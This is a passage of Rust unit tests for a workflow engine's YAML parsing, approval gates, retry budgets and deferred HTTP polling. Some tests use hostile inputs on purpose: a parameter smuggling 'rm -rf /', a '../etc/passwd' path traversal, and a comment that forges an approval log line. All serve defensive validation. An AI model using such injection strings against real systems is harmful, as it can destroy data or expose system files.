        let g = trigger(y, &[("n", "10"), ("on", "true")]).unwrap();
        assert_eq!(g.spec.tasks[0].command, ["echo", "10", "true"]);
        for (kv, want) in [
            (("n", "11"), "parameter 'n' must be at most 10"),
            (("n", "0"), "parameter 'n' must be at least 1"),
            (("n", "3; rm -rf /"), "parameter 'n' must be a whole number"),
            (("on", "yes"), "parameter 'on' must be true or false"),
            // One text per number: what a task is given is canonical.
            (("n", "+5"), "parameter 'n' must be written as 5"),
            (("n", "05"), "parameter 'n' must be written as 5"),
            (("n", "-0"), "parameter 'n' must be written as 0"),
            (("n", " 5"), "parameter 'n' must be a whole number"),
        ] {
            assert_eq!(refusal(trigger(y, &[kv])), want);
        }
        assert_eq!(
            trigger(y, &[("n", "5")]).unwrap().spec.tasks[0].command[1],
            "5"
        );
        // As JSON Schema, for a client that builds a form or a tool from it.
        let rule: ParamRule =
            serde_yaml::from_str("{ type: int, min: 1, max: 10, enum: [\"2\", \"4\"] }").unwrap();
        assert_eq!(
            rule.json_schema(),
            serde_json::json!({ "type": "integer", "enum": [2, 4], "minimum": 1, "maximum": 10 })
        );
        let rule: ParamRule =
            serde_yaml::from_str("{ pattern: \"[a-z]+\", description: d }").unwrap();
        assert_eq!(
            rule.json_schema(),
            serde_json::json!({ "type": "string", "pattern": "^(?:[a-z]+)$", "description": "d" })
        );
        // What it was before the field, it still is: a string, and no `type` key written.
        let old: ParamRule = serde_yaml::from_str("{ required: true }").unwrap();
        assert_eq!(
            serde_json::to_value(&old).unwrap(),
            serde_json::json!({ "required": true })
        );
    }

    #[test]
    fn concurrency_key_is_templated_and_needs_a_cap() {
        let y = |extra: &str| {
            format!(
                "name: w\n{extra}parameters: {{ stack: prod }}\nconcurrency_key: \"apply-{{{{ stack }}}}\"\ntasks:\n  - {{ name: a, command: [\"true\"] }}\n"
            )
        };
        let g = DagGraph::from_yaml(&y("max_active_runs: 1\n")).unwrap();
        assert_eq!(g.spec.concurrency_key.as_deref(), Some("apply-prod"));
        assert_eq!(
            trigger(&y("max_active_runs: 1\n"), &[("stack", "dev")]).unwrap().spec.concurrency_key.as_deref(),
            Some("apply-dev")
        );
        assert!(DagGraph::from_yaml(&y("")).err().unwrap().to_string().contains("needs max_active_runs"));
        let unresolved = "name: w\nmax_active_runs: 1\nconcurrency_key: \"{{ nope }}\"\ntasks:\n  - { name: a, command: [\"true\"] }\n";
        assert!(DagGraph::from_yaml(unresolved).err().unwrap().to_string().contains("no value"));
    }

    #[test]
    fn when_full_says_what_a_cap_does_and_needs_one() {
        let y = |head: &str| format!("name: w\n{head}tasks:\n  - {{ name: a, command: [\"true\"] }}\n");
        let of = |head: &str| DagGraph::from_yaml(&y(head)).map(|g| g.spec.when_full);
        let refused = |head: &str| of(head).err().unwrap().to_string();
        // Stated or not, and each of the three.
        assert_eq!(of("max_active_runs: 1\n").unwrap(), None);
        assert_eq!(of("max_active_runs: 3\nwhen_full: refuse\n").unwrap(), Some(WhenFull::Refuse));
        assert_eq!(of("max_active_runs: 3\nwhen_full: queue\n").unwrap(), Some(WhenFull::Queue));
        assert_eq!(of("max_active_runs: 1\nwhen_full: supersede\n").unwrap(), Some(WhenFull::Supersede));
        assert!(!WhenFull::default().waits() && WhenFull::Queue.waits() && WhenFull::Supersede.waits());
        // It is the cap's, and says nothing without one.
        assert!(refused("when_full: queue\n").contains("needs max_active_runs"));
        assert!(refused("max_active_runs: 0\nwhen_full: queue\n").contains("needs max_active_runs"));
        // One run takes another's place, and not one of several.
        assert!(refused("max_active_runs: 2\nwhen_full: supersede\n").contains("needs max_active_runs: 1"));
        // A word that is none of the three is no workflow.
        assert!(of("max_active_runs: 1\nwhen_full: latest\n").is_err());
        // What is written is what is kept, for a run that is read again.
        let kept = serde_yaml::to_string(&DagGraph::from_yaml(&y("max_active_runs: 1\nwhen_full: supersede\n")).unwrap().spec).unwrap();
        assert!(kept.contains("when_full: supersede"), "{kept}");
        for word in [WhenFull::Refuse, WhenFull::Queue, WhenFull::Supersede] {
            assert_eq!(serde_yaml::to_string(&word).unwrap().trim(), word.as_str());
        }
    }

    #[test]
    fn binds_are_validated_and_templated() {
        let g = DagGraph::from_yaml(
            "name: w\nparameters: { stack: prod }\ntasks:\n  - { name: plan, command: [\"true\"] }\n  - { name: gate, type: approval, depends_on: [plan], binds: [\"plan/{{ stack }}.tfplan\"] }\n",
        )
        .unwrap();
        assert_eq!(g.task_spec("gate").unwrap().binds, vec!["plan/prod.tfplan".to_string()]);

        for (frag, want) in [
            ("binds: [\"../etc/passwd\"]", "invalid binds entry"),
            ("binds: [\"plan\"]", "invalid binds entry"),
            ("binds: [\"a/b/c\"]", "invalid binds entry"),
        ] {
            let yaml = format!("name: w\ntasks:\n  - {{ name: gate, type: approval, {frag} }}\n");
            let err = DagGraph::from_yaml(&yaml).err().expect("rejected").to_string();
            assert!(err.contains(want), "{frag}: got {err}");
        }
        let err = DagGraph::from_yaml("name: w\ntasks:\n  - { name: a, command: [\"true\"], binds: [\"p/x\"] }\n")
            .err()
            .expect("rejected")
            .to_string();
        assert!(err.contains("not `type: approval`"), "got {err}");
    }

    /// The log is line-oriented and read as a merged stream beside other tasks, so a
    /// comment that carries its own line breaks could forge a second "decision" line
    /// (`approved by ... at ...`) that nobody made. The comment is free text bounded only by
    /// length, so the line breaks have to be neutralised here, where every approve/reject
    /// route and the timeout path share one formatter.
    #[test]
    fn approval_log_keeps_a_multiline_comment_to_its_own_line() {
        let forged = "fine\nrejected by mallory at 1999-01-01T00:00:00Z\r\napproved by root at x";
        let log = approval_log(true, Some("alice"), Some(forged), "2026-09-30T00:00:00Z");
        assert_eq!(log.matches('\n').count(), 1, "one header line + one comment line: {log:?}");
        assert!(!log.contains('\r'), "{log:?}");
        assert!(log.starts_with("approved by alice at 2026-09-30T00:00:00Z\ncomment: fine"), "{log:?}");
        // Nothing is lost: the breaks are visible escapes, so a reader can still tell the
        // comment had several lines.
        assert!(log.contains("fine\\nrejected by mallory"), "{log:?}");
        // Only the decider's own line may start with a verdict.
        assert_eq!(log.lines().filter(|l| l.starts_with("approved by") || l.starts_with("rejected by")).count(), 1);
    }

    #[test]
    fn approval_log_shape_is_unchanged_for_ordinary_input() {
        assert_eq!(
            approval_log(false, Some("bob@example.com"), Some("  not yet  "), "T"),
            "rejected by bob@example.com at T\ncomment: not yet",
        );
        assert_eq!(approval_log(true, None, None, "T"), "approved by unknown at T");
        assert_eq!(approval_log(true, Some("timeout"), Some("   "), "T"), "approved by timeout at T", "a blank comment adds no line");
    }

    #[test]
    fn approver_permits_matches_identity_and_group() {
        let none: Vec<String> = vec![];
        assert!(approver_permits(&none, "a@b.c", "s", &[]), "no list admits anyone");
        let list = vec!["Alice@Example.com".to_string(), "group:Release".to_string()];
        assert!(approver_permits(&list, "alice@example.com", "s", &[]));
        assert!(approver_permits(&list, "", "alice@example.com", &[]), "subject is matched too");
        assert!(approver_permits(&list, "bob@example.com", "s", &["release".to_string()]));
        assert!(!approver_permits(&list, "mallory@example.com", "m", &["dev".to_string()]));
        assert!(!approver_permits(&list, "", "", &[]), "an empty identity matches nothing");
    }

    #[test]
    fn approval_task_is_validated_and_needs_no_command() {
        // An approval gate parses without a command and carries its timeout knobs.
        let g = DagGraph::from_yaml(
            "name: w\ntasks:\n  - { name: build, command: [\"make\"] }\n  - { name: gate, type: approval, depends_on: [build], approval_timeout_secs: 3600, approval_on_timeout: approve }\n  - { name: deploy, command: [\"ship\"], depends_on: [gate] }\n",
        )
        .unwrap();
        let gate = g.task_spec("gate").unwrap();
        assert!(gate.is_approval());
        assert_eq!(gate.approval_timeout_secs, Some(3600));
        assert_eq!(gate.approval_on_timeout.as_deref(), Some("approve"));

        // An unknown type is rejected.
        let err = DagGraph::from_yaml(
            "name: w\ntasks:\n  - { name: a, type: wizardry, command: [\"true\"] }\n",
        )
        .err()
        .expect("bad type rejected")
        .to_string();
        assert!(err.contains("invalid type 'wizardry'"), "got: {err}");

        // An invalid approval_on_timeout is rejected.
        let err = DagGraph::from_yaml(
            "name: w\ntasks:\n  - { name: a, type: approval, approval_on_timeout: maybe }\n",
        )
        .err()
        .expect("bad on_timeout rejected")
        .to_string();
        assert!(err.contains("invalid approval_on_timeout 'maybe'"), "got: {err}");

        // A non-approval task still requires a command (rejected in expansion).
        let err = DagGraph::from_yaml("name: w\ntasks:\n  - { name: a }\n")
            .err()
            .expect("command-less non-approval task rejected")
            .to_string();
        assert!(
            err.contains("must set exactly one of `command`"),
            "got: {err}"
        );
    }

    #[test]
    fn retry_budgets_parse_and_survive_expansion() {
        let yaml = "\
name: w
tasks:
  - name: train
    command: [\"true\"]
    max_attempts: 3
    retry_budgets:
      gpu-ecc: 8
      nan-loss: 0
";
        let g = DagGraph::from_yaml(yaml).unwrap();
        let t = g.task_spec("train").unwrap();
        assert_eq!(t.retry_budgets.get("gpu-ecc"), Some(&8));
        assert_eq!(t.retry_budgets.get("nan-loss"), Some(&0));
        assert_eq!(t.max_attempts, 3);
    }

    #[test]
    fn a_misspelled_fault_class_is_a_parse_error_not_a_silent_no_op() {
        // The failure mode this guards: `gpu_ecc_error` parses to Unknown,
        // matches nothing at runtime, and the author believes they set a policy
        // on the code path that decides whether to spend another thousand
        // GPU-hours.
        let yaml = "\
name: w
tasks:
  - name: train
    command: [\"true\"]
    retry_budgets:
      gpu_ecc_error: 8
";
        let err = match DagGraph::from_yaml(yaml) {
            Err(e) => e.to_string(),
            Ok(_) => panic!("expected a parse error for a misspelled fault class"),
        };
        assert!(err.contains("unknown retry_budgets fault class"), "{err}");
        // The error lists the legal alternatives rather than making the author grep.
        assert!(err.contains("gpu-ecc"), "{err}");
    }

    #[test]
    fn a_non_canonical_spelling_is_rejected_rather_than_silently_never_firing() {
        // The subtle half of the typo guard. `FaultClass::parse` is tolerant on
        // purpose so it can read rows written by other builds — so `GPU_ECC`
        // *parses*, passes a naive validity check, is stored verbatim, and then
        // never matches the runtime lookup, which is by the canonical
        // `as_str()`. The author's policy silently does nothing.
        for bad in ["GPU_ECC", "Gpu-Ecc", "gpu_ecc", "canceled"] {
            let yaml = format!(
                "name: w\ntasks:\n  - {{ name: t, command: [\"true\"], retry_budgets: {{ {bad}: 8 }} }}\n"
            );
            let err = match DagGraph::from_yaml(&yaml) {
                Err(e) => e.to_string(),
                Ok(_) => panic!("expected '{bad}' to be rejected"),
            };
            assert!(err.contains("unknown retry_budgets fault class"), "{bad}: {err}");
        }
        // And the error points at the canonical spelling rather than making the
        // author diff two strings by eye.
        let yaml = "name: w\ntasks:\n  - { name: t, command: [\"true\"], retry_budgets: { GPU_ECC: 8 } }\n";
        let err = match DagGraph::from_yaml(yaml) {
            Err(e) => e.to_string(),
            Ok(_) => panic!("expected rejection"),
        };
        assert!(err.contains("did you mean 'gpu-ecc'?"), "{err}");
    }

    #[test]
    fn the_literal_unknown_class_is_a_legal_budget_key() {
        // "we looked and could not tell" is a real bucket an operator may want
        // to cap, and it round-trips through parse() to Unknown like a typo
        // would — so it needs an explicit exemption from the typo check.
        let yaml = "name: w\ntasks:\n  - { name: t, command: [\"true\"], retry_budgets: { unknown: 2 } }\n";
        let g = DagGraph::from_yaml(yaml).unwrap();
        assert_eq!(g.task_spec("t").unwrap().retry_budgets.get("unknown"), Some(&2));
    }

    #[test]
    fn task_defaults_merge_retry_budgets_per_class_not_wholesale() {
        // The task names one class; it must keep the workflow's other classes.
        let yaml = "\
name: w
task_defaults:
  retry_budgets:
    gpu-ecc: 8
    fabric-ib: 6
tasks:
  - name: a
    command: [\"true\"]
    retry_budgets:
      gpu-ecc: 2
  - name: b
    command: [\"true\"]
";
        let g = DagGraph::from_yaml(yaml).unwrap();
        let a = g.task_spec("a").unwrap();
        assert_eq!(a.retry_budgets.get("gpu-ecc"), Some(&2), "task wins its own class");
        assert_eq!(a.retry_budgets.get("fabric-ib"), Some(&6), "and inherits the rest");
        let b = g.task_spec("b").unwrap();
        assert_eq!(b.retry_budgets.get("gpu-ecc"), Some(&8));
        assert_eq!(b.retry_budgets.get("fabric-ib"), Some(&6));
    }

    /// `defer:` accepts the shapes it should and refuses the ones that would
    /// park a row nothing can resolve.
    #[test]
    fn defer_validation() {
        // Minimal valid: a command task with a kind. poll_secs defaults.
        let g = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: s, command: [submit], defer: { kind: spark-k8s } }\n",
        )
        .unwrap();
        let d = g.task_spec("s").unwrap().defer.clone().unwrap();
        assert_eq!(d.kind, "spark-k8s");
        assert_eq!(d.poll_secs, DEFAULT_DEFER_POLL_SECS, "poll_secs defaults");
        assert!(d.max_wait_secs.is_none(), "no ceiling by default — the run's deadline bounds it");

        let err = |y: &str| {
            DagGraph::from_yaml(y).err().expect("must be refused").to_string()
        };

        // An empty kind routes to no poller.
        assert!(err("name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: \"  \" } }\n")
            .contains("defer.kind is empty"));

        // A zero interval would hot-loop the sweep against someone's API.
        let zero = err("name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: k, poll_secs: 0 } }\n");
        assert!(zero.contains("defer.poll_secs=0"), "{zero}");
        assert!(zero.contains("hot-loops"), "says why, not just that: {zero}");

        // A ceiling under one interval fails the task before the first poll.
        let tight = err(
            "name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: k, poll_secs: 60, max_wait_secs: 30 } }\n",
        );
        assert!(tight.contains("max_wait_secs=30"), "{tight}");
        assert!(tight.contains("polled even once"), "{tight}");
        // Equal is fine: exactly one poll is a legitimate budget.
        DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: k, poll_secs: 60, max_wait_secs: 60 } }\n",
        )
        .unwrap();

        // Two loop operators on one row would re-submit on every "still running".
        let both = err(
            "name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: k }, repeat: { until: \"{{ output }} == done\", max_iterations: 3 } }\n",
        );
        assert!(both.contains("cannot combine `defer` with `repeat`"), "{both}");
        assert!(both.contains("both are loop operators"), "names the conflict: {both}");

        // The command-less kinds have no submit to defer.
        for (kind, extra) in [
            ("approval", ""),
            ("wait", ", wait: { for: 5s }"),
            ("workflow", ", workflow: other"),
        ] {
            let msg = err(&format!(
                "name: p\ntasks:\n  - {{ name: s, type: {kind}{extra}, defer: {{ kind: k }} }}\n"
            ));
            assert!(
                msg.contains("cannot combine `defer` with `type:"),
                "type: {kind} must be refused: {msg}"
            );
        }

        // A command-less leaf never reaches this check — expansion's
        // "exactly one of `command` (leaf) or `template` (call)" rule refuses it
        // first — so the reachable command-less shapes are the typed kinds above
        // and the template call, which `expand` refuses by name.
        let call = err(
            "name: p\ntemplates:\n  - { name: t, tasks: [{ name: inner, command: [x] }] }\n\
             tasks:\n  - { name: s, template: t, defer: { kind: k } }\n",
        );
        assert!(call.contains("cannot set `defer:` on a `template:` call"), "{call}");
        assert!(call.contains("would be dropped"), "names the silent failure: {call}");

        // A deferred gang member parks N rows on N jobs — the all-or-nothing is gone.
        let gang = err(
            "name: p\ntasks:\n  - { name: s, command: [x], gang: { size: 4 }, defer: { kind: k } }\n",
        );
        assert!(gang.contains("cannot combine `defer` with `gang`"), "{gang}");

        // `defer:` + `produces:` is accepted: a deferred task succeeds in the
        // sweep, and the sweep records dataset updates through the same path
        // the worker result does.
        DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: k }, produces: [\"s3://b/o\"] }\n",
        )
        .expect("a deferred task may declare produces:");
    }

    /// `defer.connection:` is a signpost in the open build: it names what was
    /// attempted, links the gap list, names a WORKING open path, and names the
    /// seam. The enterprise build accepts the same spec.
    #[test]
    fn defer_connection_is_gated_with_a_signpost() {
        use crate::metrics::{signpost_hits, SignpostGate};
        let spec = "name: p\ntasks:\n  - { name: s, command: [x], defer: { kind: k, connection: prod-spark } }\n";
        let before = signpost_hits(SignpostGate::DeferConnection);
        let parsed = DagGraph::from_yaml(spec);

        if cfg!(feature = "enterprise") {
            let g = parsed.expect("the enterprise build accepts a named connection");
            assert_eq!(
                g.task_spec("s").unwrap().defer.as_ref().unwrap().connection.as_deref(),
                Some("prod-spark")
            );
            return;
        }

        let msg = parsed.err().expect("the open build refuses a named connection").to_string();
        assert!(msg.contains("prod-spark"), "names what was attempted: {msg}");
        // Process-wide and shared with parallel tests: a rise, not a count.
        assert!(signpost_hits(SignpostGate::DeferConnection) > before, "the refusal is counted");
        assert!(msg.contains("not in this build"), "names the gap: {msg}");
        assert!(
            msg.contains("#what-this-build-does-not-do"),
            "links the anchor: {msg}"
        );
        assert!(msg.contains("environment:"), "names the open endpoint path: {msg}");
        assert!(msg.contains("value_from"), "names the open credential path: {msg}");
        assert!(msg.contains("dagron_engine::Seams"), "names the seam: {msg}");
    }

    /// The handle is read from the LAST matching line, so a step may log before
    /// it — and an empty handle is no handle, because parking on one produces a
    /// row no sweep can ever resolve.
    #[test]
    fn parse_handle_takes_the_last_line_and_rejects_empty() {
        assert_eq!(parse_handle("dagron::handle=abc").as_deref(), Some("abc"));
        assert_eq!(
            parse_handle("submitting...\ndagron::handle=run-1\n").as_deref(),
            Some("run-1"),
            "a step may log before the handle"
        );
        assert_eq!(
            parse_handle("dagron::handle=stale\nretrying\ndagron::handle=fresh").as_deref(),
            Some("fresh"),
            "last wins — an echoed earlier attempt must not become the handle"
        );
        assert_eq!(parse_handle("  dagron::handle=  spaced  ").as_deref(), Some("spaced"));
        assert_eq!(parse_handle("dagron::handle=").as_deref(), None, "empty is no handle");
        assert_eq!(parse_handle("dagron::handle=   ").as_deref(), None);
        assert_eq!(parse_handle("no handle here").as_deref(), None);
    }

    /// `defer.http` is checked at SUBMIT — the point being that a typo in a
    /// predicate must not survive until four hours into a poll.
    #[test]
    fn defer_http_validation() {
        let ok = DagGraph::from_yaml(
            "name: p\ntasks:\n  - name: s\n    command: [submit]\n    defer:\n      kind: spark-k8s\n      http:\n        url: \"https://api.example/jobs/{{ handle }}\"\n        headers: [{ name: Authorization, value_from: { secret: TOK } }]\n        succeed_when: \"status.applicationState.state == COMPLETED\"\n        fail_when: \"status.applicationState.state in [FAILED, SUBMISSION_FAILED]\"\n        error_from: \"status.applicationState.errorMessage\"\n",
        )
        .unwrap();
        let h = ok.task_spec("s").unwrap().defer.as_ref().unwrap().http.clone().unwrap();
        assert!(h.url.contains(HANDLE_PLACEHOLDER), "{{{{ handle }}}} survives expansion");
        assert_eq!(h.headers[0].value_from.as_ref().unwrap().secret, "TOK");

        let err = |y: &str| DagGraph::from_yaml(y).err().expect("must be refused").to_string();
        let spec = |http: &str| {
            format!("name: p\ntasks:\n  - name: s\n    command: [x]\n    defer:\n      kind: k\n      http:\n{http}")
        };

        // Scheme, not reachability — the URL still holds unexpanded templates.
        let scheme = err(&spec("        url: \"ftp://h/j\"\n        succeed_when: \"a == b\"\n"));
        assert!(scheme.contains("must be http(s)"), "{scheme}");
        assert!(err(&spec("        url: \"  \"\n        succeed_when: \"a == b\"\n")).contains("url is empty"));

        // Every predicate field is parsed, and the diagnostic names which one.
        let bad_succeed = err(&spec("        url: \"https://h/j\"\n        succeed_when: \"status.phase\"\n"));
        assert!(bad_succeed.contains("defer.http.succeed_when"), "{bad_succeed}");
        assert!(bad_succeed.contains("expected `path == VALUE`"), "{bad_succeed}");

        let bad_fail = err(&spec(
            "        url: \"https://h/j\"\n        succeed_when: \"a == b\"\n        fail_when: \"a in b\"\n",
        ));
        assert!(bad_fail.contains("defer.http.fail_when"), "{bad_fail}");
        assert!(bad_fail.contains("bracketed list"), "{bad_fail}");

        let bad_path = err(&spec(
            "        url: \"https://h/j\"\n        succeed_when: \"a == b\"\n        error_from: \"a..b\"\n",
        ));
        assert!(bad_path.contains("defer.http.error_from"), "{bad_path}");
        assert!(bad_path.contains("empty segment"), "{bad_path}");

        let no_name = err(&spec(
            "        url: \"https://h/j\"\n        succeed_when: \"a == b\"\n        headers: [{ name: \"\", value: v }]\n",
        ));
        assert!(no_name.contains("header with no name"), "{no_name}");
    }

    /// `defer.http.cancel` is checked at SUBMIT like the rest of the block, and
    /// its verb defaults to DELETE.
    #[test]
    fn defer_http_cancel_validation() {
        let spec = |cancel: &str| {
            format!(
                "name: p\ntasks:\n  - name: s\n    command: [x]\n    defer:\n      kind: k\n      http:\n        url: \"https://h/j/{{{{ handle }}}}\"\n        succeed_when: \"a == b\"\n        cancel:\n{cancel}"
            )
        };
        let ok = DagGraph::from_yaml(&spec("          url: \"https://h/j/{{ handle }}\"\n")).unwrap();
        let c = ok.task_spec("s").unwrap().defer.as_ref().unwrap().http.clone().unwrap().cancel.unwrap();
        assert_eq!(c.method(), "DELETE", "DELETE is the default");
        assert!(c.url.contains(HANDLE_PLACEHOLDER), "{{{{ handle }}}} survives expansion");
        assert!(c.body.is_none());

        let post = DagGraph::from_yaml(&spec(
            "          url: \"https://h/cancel\"\n          method: post\n          body: '{\"run_id\": \"{{ handle }}\"}'\n",
        ))
        .unwrap();
        let c = post.task_spec("s").unwrap().defer.as_ref().unwrap().http.clone().unwrap().cancel.unwrap();
        assert_eq!(c.method(), "POST", "case-insensitive");
        assert!(c.body.unwrap().contains("{{ handle }}"));

        let err = |y: &str| DagGraph::from_yaml(y).err().expect("must be refused").to_string();
        let scheme = err(&spec("          url: \"ftp://h/j\"\n"));
        assert!(scheme.contains("defer.http.cancel.url must be http(s)"), "{scheme}");
        let verb = err(&spec("          url: \"https://h/j\"\n          method: GET\n"));
        assert!(verb.contains("defer.http.cancel.method"), "{verb}");
        assert!(verb.contains("DELETE, POST, PUT, PATCH"), "{verb}");
    }

    /// The http block templates per fan-out instance, but `{{ handle }}` is
    /// runtime state and must reach the poller unsubstituted.
    #[test]
    fn defer_http_templates_per_instance_but_leaves_the_handle_alone() {
        let g = DagGraph::from_yaml(
            "name: p\nparameters: { host: api.example }\ntasks:\n  - name: s\n    command: [x]\n    defer:\n      kind: k\n      http:\n        url: \"https://{{ host }}/jobs/{{ handle }}\"\n        succeed_when: \"state == DONE\"\n",
        )
        .unwrap();
        let h = g.task_spec("s").unwrap().defer.as_ref().unwrap().http.clone().unwrap();
        assert_eq!(h.url, "https://api.example/jobs/{{ handle }}");
    }

    /// Every signpost in the product asserts the same four properties.
    ///
    /// A source scan rather than a shared helper crates call, because no such
    /// helper can reach them all: `dagron-crypto` has zero dagron dependencies,
    /// `dagron-core` and `dagron-source` are *upstream* of `dagron-engine`, and
    /// `dagron-api` never builds a `Seams`. One test that reads the tree covers
    /// every crate regardless of which way the dependency arrows point.
    ///
    /// The bar: a gate is a **signpost, not a dead end** — it names what was
    /// attempted, and it names what to do instead in this build.
    /// Before this test the eight signposts asserted
    /// mutually different subsets of that — `source.rs` checked the fallback and
    /// the seam but not the anchor, `fleet.rs` and `link.rs` checked the anchor
    /// and the fallback but not the seam, `crypto` checked only that the gap was
    /// named, and the engine's 403 was asserted by nothing at all. A funnel
    /// whose steps each enforce a different rule is a funnel that leaks.
    #[test]
    fn every_signpost_names_the_gap_and_a_way_forward() {
        // Split so this test does not match its own source.
        let anchor = concat!("#what-this-build", "-does-not-do");
        // The message, not its neighbourhood. A fixed character window around
        // the anchor reaches into whatever code happens to sit nearby, and in a
        // large file that almost always contains one of the markers below — so
        // the test passes for a signpost that says nothing. Measured: a
        // deliberately dead-end signpost injected into dagron-artifact passed a
        // 1400-character window and fails this one.
        //
        // A signpost is a run of consecutive non-blank lines: a `bail!(…);`, a
        // `const` with its doc comment, or a paragraph of `//!`. Bounding the
        // window at the blank lines either side is exactly that run.
        fn message_block(src: &str, at: usize) -> String {
            let strip = |l: &str| {
                l.trim()
                    .trim_start_matches("//!")
                    .trim_start_matches("///")
                    .trim_start_matches("//")
                    .trim()
                    .trim_end_matches('\\')
                    .trim()
                    .to_string()
            };
            let lines: Vec<&str> = src.lines().collect();
            let idx = src[..at].matches('\n').count();
            let mut lo = idx;
            while lo > 0 && !strip(lines[lo - 1]).is_empty() {
                lo -= 1;
            }
            let mut hi = idx;
            while hi + 1 < lines.len() && !strip(lines[hi + 1]).is_empty() {
                hi += 1;
            }
            lines[lo..=hi].iter().map(|l| strip(l)).collect::<Vec<_>>().join(" ")
        }

        let root = concat!(env!("CARGO_MANIFEST_DIR"), "/../..");
        let mut checked = 0;
        let mut offenders: Vec<String> = Vec::new();

        let mut stack = vec![std::path::PathBuf::from(root).join("crates")];
        while let Some(dir) = stack.pop() {
            for entry in std::fs::read_dir(&dir).expect("read crates/") {
                let path = entry.unwrap().path();
                if path.is_dir() {
                    // `target/` holds build output, not source we author.
                    if path.file_name().is_some_and(|n| n == "target") {
                        continue;
                    }
                    stack.push(path);
                    continue;
                }
                if path.extension().and_then(|s| s.to_str()) != Some("rs") {
                    continue;
                }
                let src = std::fs::read_to_string(&path).unwrap();
                let mut from = 0;
                while let Some(rel) = src[from..].find(anchor) {
                    let at = from + rel;
                    from = at + anchor.len();
                    // Skip the assertions in this test file and in each
                    // signpost's own unit test: they quote the anchor to check
                    // for it, and are not themselves signposts.
                    let line_start = src[..at].rfind('\n').map(|i| i + 1).unwrap_or(0);
                    let line_end = src[at..].find('\n').map(|i| at + i).unwrap_or(src.len());
                    if src[line_start..line_end].trim_start().starts_with("assert") {
                        continue;
                    }
                    checked += 1;
                    let w = message_block(&src, at);
                    let w = w.split_whitespace().collect::<Vec<_>>().join(" ");
                    let w = w.as_str();

                    // 1. Names the gap.
                    let lower = w.to_ascii_lowercase();
                    let names_gap = lower.contains("not in this build")
                        || lower.contains("not bundled in this build");
                    // 2. Names what to do INSTEAD — a working open path, a seam
                    //    to plug into, or the page that documents one. This is
                    //    the property that separates a signpost from a refusal.
                    //
                    //    The gap phrase is removed FIRST, and that is not a
                    //    detail: "this build" is the strongest marker of an
                    //    alternative ("This build streams with SOURCE=stream"),
                    //    but it is also inside the gap phrase itself, so
                    //    matching it against the whole message makes the check
                    //    vacuous — every signpost passes by saying only that it
                    //    is not in this build. Measured: a deliberately
                    //    dead-end signpost injected into dagron-artifact passed
                    //    until this line existed.
                    // Lowercased: a signpost's alternative is a new sentence
                    // ("This build runs one unit", dagron-source), so a
                    // case-sensitive match misses the capital that starts it.
                    let rest = w
                        .to_ascii_lowercase()
                        .replace("not in this build", "")
                        .replace("not bundled in this build", "");
                    let names_way_forward =
                        ["this build", "docs/", "seams", "sourcefactory", "externalpoller",
                         "unset ", "instead", "the open build"]
                            .iter()
                            .any(|m| rest.contains(m));
                    if !(names_gap && names_way_forward) {
                        let line = src[..at].matches('\n').count() + 1;
                        offenders.push(format!(
                            "{}:{line}: gap={names_gap} way_forward={names_way_forward}",
                            path.strip_prefix(root).unwrap_or(&path).display()
                        ));
                    }
                }
            }
        }

        assert!(checked >= 8, "expected the product's signposts, found {checked}");
        assert!(
            offenders.is_empty(),
            "a gate must be a signpost, not a dead end — each of these names the gap without \
             naming a way forward:\n  {}",
            offenders.join("\n  ")
        );
    }
}
